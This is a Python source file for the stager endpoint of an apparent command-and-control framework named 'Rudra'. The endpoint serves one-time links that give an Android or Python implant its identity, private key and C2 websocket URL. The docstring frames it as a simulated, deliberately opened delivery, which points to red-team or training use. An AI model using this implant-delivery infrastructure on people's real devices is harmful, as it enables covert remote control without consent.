"""Stager delivery (docs/PROTOCOL.md section 5, "Stager delivery").

GET /dl/{token} (no auth; the token is the secret) serves the bootstrap
identity for the agent the link is bound to:

    {"agent_id", "agent_key", "agent_priv", "c2_url", "label",
     "protocol_version"}

This is the simulated one-click delivery: the operator shares the link,
the recipient deliberately opens it, and the implant (the Rudra Android
agent or the Python reference agent) fetches the JSON to learn its own
identity and C2 endpoint. No code is auto-executed by the page itself.
"""
from __future__ import annotations

import json

from fastapi import APIRouter, HTTPException, Response

from rudra import protocol as p
from server.store import Store

def build_router(store: Store, config) -> APIRouter:
    router = APIRouter(tags=["stager"])

    @router.get("/dl/{token}")
    async def stager(token: str):
        link = await store.get_link(token)
        if link is None:
            raise HTTPException(404, "unknown link")
        agent = await store.get_agent(link["agent_id"])
        if agent is None or agent["revoked"] or not agent["key_priv"]:
            raise HTTPException(404, "unknown link")
        if not link["used"]:
            await store.mark_link_used(token)
            await store.event("link.used", agent["id"],
                              f"stager link delivered: {link['label']}")
        host = "localhost" if config.host == "0.0.0.0" else config.host
        body = {
            "agent_id": agent["id"],
            "agent_key": agent["key_pub"],
            "agent_priv": agent["key_priv"],
            "c2_url": f"ws://{host}:{config.port}/c2",
            "http_base": f"http://{host}:{config.port}",
            "label": link["label"],
            "protocol_version": p.PROTOCOL_VERSION,
        }
        return Response(content=json.dumps(body, indent=2),
                        media_type="application/json")

    return router
